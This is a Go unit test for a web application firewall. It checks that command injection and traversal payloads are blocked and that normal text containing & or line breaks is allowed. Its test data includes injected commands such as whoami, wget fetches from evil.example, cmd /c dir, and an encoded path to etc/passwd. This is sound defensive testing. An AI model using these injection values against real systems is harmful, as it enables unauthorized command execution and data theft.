package waf

import (
	"net/http/httptest"
	"strings"
	"testing"
)

// Command injection and traversal forms added in 0.20.0, and the normal
// requests that must stay allowed while catching them.
func TestCmdiAndTraversalForms(t *testing.T) {
	e := newTestEngine(t)
	query := func(v string) bool {
		return e.Inspect(httptest.NewRequest("GET", "/view?file="+v, nil), nil).Attack
	}
	body := func(b string) bool {
		r := httptest.NewRequest("POST", "/api/run", strings.NewReader(b))
		r.Header.Set("Content-Type", "application/json")
		return e.Inspect(r, []byte(b)).Attack
	}
	for _, v := range []string{"a.txt%26id", "x%26whoami", "x%26wget%20http://evil.example/x", "x%26cmd%20/c%20dir",
		"%uff0e%uff0e%255cetc%255cpasswd"} {
		if !query(v) {
			t.Errorf("query %q not blocked", v)
		}
	}
	for _, b := range []string{`{"file":"x\nid"}`, `{"file":"a.txt%0awget -qO- evil.example"}`, `{"host":"x\ncmd /c dir"}`,
		`{"host":"127.0.0.1\nsleep 5"}`, `{"f":"x\ncat /etc/hosts"}`} {
		if !body(b) {
			t.Errorf("body %s not blocked", b)
		}
	}
	// Must stay allowed: GraphQL lists fields one per line ("id"), and
	// ordinary text uses & and line breaks.
	for _, b := range []string{
		`{"query":"query Q {\n  user {\n    id\n    name\n  }\n}"}`,
		`{"message":"Tom & Jerry\nid card photo attached"}`,
		`{"note":"R&D meeting\nsleep well everyone"}`,
	} {
		if body(b) {
			t.Errorf("normal body %s blocked", b)
		}
	}
	for _, v := range []string{"Tom%26Jerry", "R%26D%20report", "salt%26pepper"} {
		if query(v) {
			t.Errorf("normal query %q blocked", v)
		}
	}
}
